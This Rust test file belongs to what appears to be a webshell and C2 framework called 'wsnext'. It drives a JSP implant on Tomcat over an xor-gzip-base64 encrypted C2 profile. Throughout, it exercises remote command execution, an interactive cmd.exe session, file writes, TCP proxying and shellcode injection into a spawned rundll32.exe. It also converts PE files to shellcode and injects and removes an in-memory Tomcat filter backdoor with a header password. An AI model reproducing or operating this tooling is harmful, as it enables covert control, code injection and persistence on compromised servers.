//! Live JDK compatibility probe for the self-developed Java runtime.
//!
//! Reads `WSNEXT_PROBE_URL` (default `http://127.0.0.1:18080/wsnext_jdk.jsp`) and drives the
//! WSNP v1 protocol through a `default_json` C2 profile, loading and exercising every bundled
//! runtime module. Intended to be run once per Tomcat/JDK combination.

use std::sync::Arc;
use std::time::Duration;

use serde_json::{json, Value};
use ws_core::model::{ShellAuth, ShellProfile};
use ws_runtime::wsnp::WsDriver;
use ws_runtime::{Operation, OperationResult, RuntimeDriver, ShellClient};
use ws_traffic::{C2Profile, ProfileCodec, TrafficCodec};
use ws_transport::{HttpClientConfig, ProfileChannel, RequestChannel};

const PROFILE_YAML: &str = r#"name: default_json
supportPayload:
  - java
requestEncryptionChain: "xor->gzip->base64->json"
responseDecryptionChain: "xor->gzip->base64->json"
request:
  requestMethod: POST
  requestHeaders:
    Content-Type: application/json
  requestBody: "@@@CHANNEL"
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
"#;

fn make_client(url: &str) -> ShellClient {
    let profile = ShellProfile {
        id: "jdk-matrix".into(),
        url: url.to_string(),
        runtime: ws_core::model::RuntimeKind::Java,
        payload: "wsnext".into(),
        cryption: "xor".into(),
        c2_profile: "default_json".into(),
        auth: ShellAuth {
            password: "wsnext-bind-key!".into(),
            secret_key: "689d8c242be5f6f0".into(),
            runtime_key: String::new(),
        },
        timeouts: ws_core::model::Timeouts {
            connect_ms: 5000,
            read_ms: 20000,
        },
        ..Default::default()
    };
    let c2 = Arc::new(C2Profile::parse("default_json", PROFILE_YAML).expect("parse profile"));
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let channel: Arc<dyn RequestChannel> = Arc::new(
        ProfileChannel::new(
            c2,
            profile.url.clone(),
            cfg,
            profile.default_request_headers(),
        )
        .unwrap(),
    );
    ShellClient::new(profile, codec, channel)
}

async fn invoke(
    driver: &WsDriver,
    client: &ShellClient,
    module: &str,
    method: &str,
    args: Value,
) -> Result<Value, String> {
    let params_json = json!({"method": method, "args": args}).to_string();
    match driver
        .execute(
            client,
            Operation::ModuleInvoke {
                module: module.to_string(),
                params_json,
            },
        )
        .await
    {
        Ok(OperationResult::Json { json }) => {
            serde_json::from_str(&json).map_err(|e| e.to_string())
        }
        Ok(other) => Err(format!("unexpected result: {other:?}")),
        Err(e) => Err(e.to_string()),
    }
}

fn summarize(v: &Value) -> String {
    let s = v.to_string();
    let mut out: String = s.chars().take(220).collect();
    if s.chars().count() > 220 {
        out.push_str("...");
    }
    out
}

#[tokio::test]
#[ignore = "requires a running Tomcat with deployed wsnext_jdk.jsp"]
async fn jdk_matrix_probe() {
    let url = std::env::var("WSNEXT_PROBE_URL")
        .unwrap_or_else(|_| "http://127.0.0.1:18080/wsnext_jdk.jsp".to_string());
    let client = make_client(&url);
    let driver = WsDriver::new();
    let mut fails: Vec<String> = Vec::new();
    let mut report = |name: &str, ok: bool, detail: String| {
        println!(
            "PROBE {} {} {}",
            if ok { "OK  " } else { "FAIL" },
            name,
            detail
        );
        if !ok {
            fails.push(name.to_string());
        }
    };

    match driver.execute(&client, Operation::Info).await {
        Ok(OperationResult::Basic(b)) => report(
            "ping",
            true,
            format!(
                "os={} user={} arch={} host={}",
                b.os, b.user, b.arch, b.hostname
            ),
        ),
        Ok(other) => report("ping", false, format!("unexpected {other:?}")),
        Err(e) => {
            report("ping", false, e.to_string());
            println!("PROBE SUMMARY fatal: cannot reach runtime; {}", e);
            panic!("runtime unreachable: {e}");
        }
    }

    match driver
        .execute(
            &client,
            Operation::Cmd {
                command: "echo matrix-ok".into(),
            },
        )
        .await
    {
        Ok(OperationResult::Cmd { exit_code, stdout }) => report(
            "cmdexec.exec",
            exit_code == 0 && stdout.contains("matrix-ok"),
            format!("exit={exit_code} out={:?}", stdout.trim()),
        ),
        Ok(other) => report("cmdexec.exec", false, format!("unexpected {other:?}")),
        Err(e) => report("cmdexec.exec", false, e.to_string()),
    }

    let base_calls: Vec<(&str, &str, Value)> = vec![
        ("info", "basic", json!({})),
        ("info", "props", json!({})),
        ("info", "env", json!({})),
        ("fileman", "pwd", json!({})),
        ("fileman", "list", json!({"path": "C:\\Windows\\Temp"})),
        ("interactive_shell", "listSessions", json!({})),
        ("tcp_proxy", "list", json!({})),
        ("jvm_process", "info", json!({})),
        ("jvm_process", "list", json!({})),
        ("taskmanager", "list", json!({})),
        ("memoryspider", "scan", json!({"mode": "fast"})),
        ("memshell", "info", json!({})),
        ("memshell", "list", json!({})),
        ("bof", "info", json!({})),
        ("bof", "run", json!({})),
        ("reflective_dll", "info", json!({})),
        ("reflective_dll", "run", json!({})),
        ("database", "drivers", json!({})),
        ("coderunner", "classloader", json!({})),
        (
            "coderunner",
            "run",
            json!({"language": "js", "code": "6*7"}),
        ),
        ("screen", "info", json!({})),
        ("portscan", "info", json!({})),
        ("socks5", "info", json!({})),
        ("shellcode", "info", json!({})),
    ];
    for (module, method, args) in base_calls {
        let name = format!("{module}.{method}");
        match invoke(&driver, &client, module, method, args).await {
            Ok(v) => {
                let success = v.get("success").and_then(Value::as_bool);
                // info/list/scan style modules either report success=true or return structured data.
                let unsupported_lang = v
                    .get("error")
                    .and_then(|e| e.get("code"))
                    .and_then(Value::as_str)
                    == Some("unsupported_language");
                // BOF / reflective DLL are placeholders; JS engine is absent on JDK 15+.
                let ok = success != Some(false)
                    || name == "bof.run"
                    || name == "reflective_dll.run"
                    || unsupported_lang;
                report(&name, ok, summarize(&v));
            }
            Err(e) => report(&name, false, e),
        }
    }

    // File write/read/delete roundtrip.
    let tmp = format!(
        "C:\\Windows\\Temp\\wsnext_matrix_{}.txt",
        std::process::id()
    );
    let w = invoke(
        &driver,
        &client,
        "fileman",
        "write",
        json!({"path": tmp, "data_b64": "bWF0cml4", "data": "bWF0cml4"}),
    )
    .await;
    let r = invoke(&driver, &client, "fileman", "read", json!({"path": tmp})).await;
    let d = invoke(&driver, &client, "fileman", "delete", json!({"path": tmp})).await;
    report(
        "fileman.write_read_delete",
        w.as_ref().map(|v| v["success"] == true).unwrap_or(false)
            && r.as_ref().map(|v| v["success"] == true).unwrap_or(false)
            && d.as_ref().map(|v| v["success"] == true).unwrap_or(false),
        format!(
            "w={} r={} d={}",
            w.map(|v| summarize(&v)).unwrap_or_else(|e| e),
            r.map(|v| summarize(&v)).unwrap_or_else(|e| e),
            d.map(|v| summarize(&v)).unwrap_or_else(|e| e)
        ),
    );

    // H2 JDBC roundtrip (driver jar shipped on demand by WsDriver; H2 1.4.200 needs Java 8+).
    let h2_conn =
        json!({"driver": "h2", "database": "mem:wsnext_matrix", "username": "sa", "password": ""});
    let h2_create = invoke(
        &driver,
        &client,
        "database",
        "execute",
        json!({"connection": h2_conn, "sql": "CREATE TABLE IF NOT EXISTS t_matrix(id INT PRIMARY KEY, name VARCHAR(64))"}),
    )
    .await;
    let h2_insert = invoke(
        &driver,
        &client,
        "database",
        "execute",
        json!({"connection": h2_conn, "sql": "MERGE INTO t_matrix KEY(id) VALUES(1, 'matrix-db-ok')"}),
    )
    .await;
    let h2_select = invoke(
        &driver,
        &client,
        "database",
        "query",
        json!({"connection": h2_conn, "sql": "SELECT id, name FROM t_matrix"}),
    )
    .await;
    let h2_ok = h2_create
        .as_ref()
        .map(|v| v["success"] == true)
        .unwrap_or(false)
        && h2_insert
            .as_ref()
            .map(|v| v["success"] == true)
            .unwrap_or(false)
        && h2_select
            .as_ref()
            .map(|v| v["rows"][0][1] == "matrix-db-ok")
            .unwrap_or(false);
    report(
        "database.h2_roundtrip",
        h2_ok,
        format!(
            "create={} insert={} select={}",
            h2_create.map(|v| summarize(&v)).unwrap_or_else(|e| e),
            h2_insert.map(|v| summarize(&v)).unwrap_or_else(|e| e),
            h2_select.map(|v| summarize(&v)).unwrap_or_else(|e| e)
        ),
    );

    // Interactive shell start/submit/poll/stop.
    match invoke(
        &driver,
        &client,
        "interactive_shell",
        "start",
        json!({"program": "cmd.exe"}),
    )
    .await
    {
        Ok(start) => {
            let sid = start["sessionId"].as_str().unwrap_or("").to_string();
            let sub = invoke(
                &driver,
                &client,
                "interactive_shell",
                "submitLine",
                json!({"sessionId": sid, "line": "echo matrix-shell-ok"}),
            )
            .await;
            tokio::time::sleep(Duration::from_millis(300)).await;
            let poll = invoke(
                &driver,
                &client,
                "interactive_shell",
                "poll",
                json!({"sessionId": sid, "cursor": 0}),
            )
            .await;
            let out = poll
                .as_ref()
                .ok()
                .and_then(|v| v["outputBase64"].as_str())
                .map(|b| {
                    let bytes = ws_core::encoding::b64_decode(b).unwrap_or_default();
                    String::from_utf8_lossy(&bytes).into_owned()
                })
                .unwrap_or_default();
            let stop = invoke(
                &driver,
                &client,
                "interactive_shell",
                "stop",
                json!({"sessionId": sid}),
            )
            .await;
            let ok = start["success"] == true
                && sub.as_ref().map(|v| v["success"] == true).unwrap_or(false)
                && out.contains("matrix-shell-ok")
                && stop.as_ref().map(|v| v["success"] == true).unwrap_or(false);
            report(
                "interactive_shell.session",
                ok,
                format!(
                    "sid={sid} sub_ok={:?} out={:?} stop_ok={:?}",
                    sub.is_ok(),
                    out.trim(),
                    stop.is_ok()
                ),
            );
        }
        Err(e) => report("interactive_shell.session", false, e),
    }

    // TCP proxy connect/close to the Tomcat port on which the runtime itself listens.
    match invoke(
        &driver,
        &client,
        "tcp_proxy",
        "connect",
        json!({"host": "127.0.0.1", "port": 18080, "timeout": 3000}),
    )
    .await
    {
        Ok(conn) => {
            let cid = conn["channelId"].as_str().unwrap_or("").to_string();
            let closed = invoke(
                &driver,
                &client,
                "tcp_proxy",
                "close",
                json!({"channelId": cid}),
            )
            .await;
            report(
                "tcp_proxy.connect_close",
                conn["success"] == true
                    && closed
                        .as_ref()
                        .map(|v| v["success"] == true)
                        .unwrap_or(false),
                format!("cid={cid}"),
            );
        }
        Err(e) => report("tcp_proxy.connect_close", false, e),
    }

    // Zip module compress/list/extract.
    let zdir = format!(
        "C:\\Windows\\Temp\\wsnext_matrix_zip_{}",
        std::process::id()
    );
    let zarc = format!("{zdir}.zip");
    let zout = format!("{zdir}_out");
    let _ = invoke(&driver, &client, "fileman", "mkdir", json!({"path": zdir})).await;
    let _ = invoke(
        &driver,
        &client,
        "fileman",
        "write",
        json!({"path": format!("{zdir}\\a.txt"), "data_b64": "emlw", "data": "emlw"}),
    )
    .await;
    let zc = invoke(
        &driver,
        &client,
        "zip_compress",
        "compress",
        json!({"sourcePath": zdir, "archivePath": zarc, "compressionLevel": 6}),
    )
    .await;
    let zl = invoke(&driver, &client, "zip_list", "list", json!({"path": zarc})).await;
    let ze = invoke(
        &driver,
        &client,
        "zip_extract",
        "extract",
        json!({"archivePath": zarc, "destPath": zout}),
    )
    .await;
    let ok = zc.as_ref().map(|v| v["success"] == true).unwrap_or(false)
        && zl.as_ref().map(|v| v["success"] == true).unwrap_or(false)
        && ze.as_ref().map(|v| v["success"] == true).unwrap_or(false);
    report(
        "zip.compress_list_extract",
        ok,
        format!(
            "c={} l={} e={}",
            zc.map(|v| summarize(&v)).unwrap_or_else(|e| e),
            zl.map(|v| summarize(&v)).unwrap_or_else(|e| e),
            ze.map(|v| summarize(&v)).unwrap_or_else(|e| e)
        ),
    );
    let _ = invoke(&driver, &client, "fileman", "delete", json!({"path": zdir})).await;
    let _ = invoke(&driver, &client, "fileman", "delete", json!({"path": zarc})).await;
    let _ = invoke(&driver, &client, "fileman", "delete", json!({"path": zout})).await;

    // Shellcode module end-to-end: shared native asset upload, local/spawn injection and
    // memfile staging for large payloads (all through the running target JVM).
    {
        let sc_info = invoke(&driver, &client, "shellcode", "info", json!({})).await;
        let info_ok = sc_info
            .as_ref()
            .map(|v| v["success"] == true && v["supported"] == true)
            .unwrap_or(false);
        let sc_local = invoke(
            &driver,
            &client,
            "shellcode",
            "local",
            json!({"shellcodeHex": "C3", "waitMs": 200}),
        )
        .await;
        let local_ok = sc_local
            .as_ref()
            .map(|v| v["success"] == true)
            .unwrap_or(false);
        let sc_spawn = invoke(
            &driver,
            &client,
            "shellcode",
            "run",
            json!({
                "shellcodeHex": "C3",
                "type": "spawn",
                "excuteFile": r"C:\Windows\System32\rundll32.exe",
                "readWaitTime": 200,
                "terminate": true
            }),
        )
        .await;
        let spawn_ok = sc_spawn
            .as_ref()
            .map(|v| v["success"] == true)
            .unwrap_or(false);
        report(
            "shellcode.info_local_spawn",
            info_ok && local_ok && spawn_ok,
            format!(
                "info={} local={} spawn={}",
                sc_info.map(|v| summarize(&v)).unwrap_or_else(|e| e),
                sc_local.map(|v| summarize(&v)).unwrap_or_else(|e| e),
                sc_spawn.map(|v| summarize(&v)).unwrap_or_else(|e| e)
            ),
        );

        // >64KB payload: driver stages it on the target as a memfile (chunked fileman write).
        let mut big = vec![0x90u8; 120 * 1024];
        big[0] = 0xC3;
        let big_hex: String = big.iter().map(|b| format!("{b:02x}")).collect();
        let sc_mem = invoke(
            &driver,
            &client,
            "shellcode",
            "local",
            json!({"shellcodeHex": big_hex, "waitMs": 200}),
        )
        .await;
        let mem_ok = sc_mem
            .as_ref()
            .map(|v| v["success"] == true && v["shellcodeSize"] == 122880)
            .unwrap_or(false);
        report(
            "shellcode.memfile_large_payload",
            mem_ok,
            format!(
                "res={}",
                sc_mem.map(|v| summarize(&v)).unwrap_or_else(|e| e)
            ),
        );

        // Optional PE conversion + spawn (set WSNEXT_PROBE_PE to a local PE64 exe path).
        if let Ok(pe_path) = std::env::var("WSNEXT_PROBE_PE") {
            match std::fs::read(&pe_path) {
                Ok(pe_bytes) => {
                    let pe_b64 = ws_core::encoding::b64_encode(&pe_bytes);
                    let conv = invoke(
                        &driver,
                        &client,
                        "shellcode",
                        "peToShellcode",
                        json!({"peBase64": pe_b64}),
                    )
                    .await;
                    let conv_ok = conv
                        .as_ref()
                        .map(|v| v["success"] == true && v["shellcodeBase64"].is_string())
                        .unwrap_or(false);
                    let run = if conv_ok {
                        invoke(
                            &driver,
                            &client,
                            "shellcode",
                            "run",
                            json!({
                                "peBase64": pe_b64,
                                "type": "spawn",
                                "excuteFile": r"C:\Windows\System32\rundll32.exe",
                                "readWaitTime": 2000,
                                "terminate": true
                            }),
                        )
                        .await
                    } else {
                        Err("conversion failed".to_string())
                    };
                    let run_ok = run
                        .as_ref()
                        .map(|v| v["success"] == true && v["convertedFrom"] == "pe")
                        .unwrap_or(false);
                    report(
                        "shellcode.pe_convert_spawn",
                        conv_ok && run_ok,
                        format!(
                            "conv={} run={}",
                            conv.map(|v| summarize(&v)).unwrap_or_else(|e| e),
                            run.map(|v| summarize(&v)).unwrap_or_else(|e| e)
                        ),
                    );
                }
                Err(e) => report(
                    "shellcode.pe_convert_spawn",
                    false,
                    format!("cannot read {pe_path}: {e}"),
                ),
            }
        }
    }

    // Optional self-developed Tomcat memshell lifecycle (set WSNEXT_PROBE_MEMSHELL=1).
    if std::env::var("WSNEXT_PROBE_MEMSHELL").ok().as_deref() == Some("1") {
        let base = url
            .rsplit_once('/')
            .map(|(b, _)| b.to_string())
            .unwrap_or_else(|| url.clone());
        let route = "/wsnext-matrix-ms";
        let inject = invoke(
            &driver,
            &client,
            "memshell",
            "inject",
            json!({
                "urlPattern": route,
                "filterName": "wsnext_matrix_ms",
                "password": "matrix-pass",
                "headerName": "X-Wsnext-Bind",
                "secretKey": ""
            }),
        )
        .await;
        let cfg = HttpClientConfig {
            connect_timeout_ms: 5000,
            read_timeout_ms: 10000,
            ..Default::default()
        };
        let http = ws_transport::PlainHttpChannel::new(cfg).expect("plain http channel");
        let ms_url = format!("{base}{route}");
        let ping_req = ws_transport::RawRequest {
            url: ms_url.clone(),
            method: "POST".to_string(),
            headers: vec![
                ("X-Wsnext-Bind".to_string(), "matrix-pass".to_string()),
                ("Content-Type".to_string(), "application/json".to_string()),
            ],
            body: b"{\"op\":\"ping\"}".to_vec(),
            timeout: Some(Duration::from_secs(10)),
        };
        let ping = http.send(ping_req).await;
        let ping_ok = ping
            .as_ref()
            .map(|r| r.status == 200 && String::from_utf8_lossy(&r.body).contains("\"pong\":true"))
            .unwrap_or(false);
        let exec_req = ws_transport::RawRequest {
            url: ms_url.clone(),
            method: "POST".to_string(),
            headers: vec![
                ("X-Wsnext-Bind".to_string(), "matrix-pass".to_string()),
                ("Content-Type".to_string(), "application/json".to_string()),
            ],
            body: b"{\"op\":\"exec\",\"cmd\":\"echo matrix-ms-ok\"}".to_vec(),
            timeout: Some(Duration::from_secs(10)),
        };
        let exec = http.send(exec_req).await;
        let exec_ok = exec
            .as_ref()
            .map(|r| r.status == 200 && String::from_utf8_lossy(&r.body).contains("matrix-ms-ok"))
            .unwrap_or(false);
        let remove = invoke(&driver, &client, "memshell", "remove", json!({})).await;
        let after_req = ws_transport::RawRequest {
            url: ms_url.clone(),
            method: "POST".to_string(),
            headers: vec![
                ("X-Wsnext-Bind".to_string(), "matrix-pass".to_string()),
                ("Content-Type".to_string(), "application/json".to_string()),
            ],
            body: b"{\"op\":\"ping\"}".to_vec(),
            timeout: Some(Duration::from_secs(10)),
        };
        let after = http.send(after_req).await;
        let after_gone = after.map(|r| r.status == 404).unwrap_or(false);
        report(
            "memshell.inject_ping_exec_remove",
            inject
                .as_ref()
                .map(|v| v["success"] == true)
                .unwrap_or(false)
                && ping_ok
                && exec_ok
                && remove
                    .as_ref()
                    .map(|v| v["success"] == true)
                    .unwrap_or(false)
                && after_gone,
            format!(
                "inject={} ping={} exec={} remove={} after404={}",
                inject.map(|v| summarize(&v)).unwrap_or_else(|e| e),
                ping_ok,
                exec_ok,
                remove.map(|v| summarize(&v)).unwrap_or_else(|e| e),
                after_gone
            ),
        );
    }

    println!("PROBE SUMMARY fails={} [{}]", fails.len(), fails.join(","));
}
